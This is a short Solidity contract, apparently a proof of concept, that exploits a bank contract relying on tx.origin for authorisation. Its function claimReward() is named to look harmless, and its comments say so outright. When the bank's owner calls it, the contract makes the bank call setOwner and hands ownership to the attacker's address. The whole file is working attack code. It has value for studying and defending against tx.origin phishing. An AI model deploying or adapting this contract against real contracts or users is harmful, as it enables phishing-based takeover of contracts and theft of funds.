// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVulnerableBank {
    function setOwner(address newOwner) external;
}

contract TxOriginAttacker {
    IVulnerableBank public immutable bank;
    address public immutable attacker;

    constructor(address _bank, address _attacker) {
        bank = IVulnerableBank(_bank);
        attacker = _attacker;
    }

    // Disguised as something harmless, e.g. "claimReward()".
    // The owner calls this directly (tx.origin == owner), so the
    // bank's check passes even though the call to setOwner comes
    // from this contract, not from the owner.
    function claimReward() external {
        bank.setOwner(attacker);
    }
}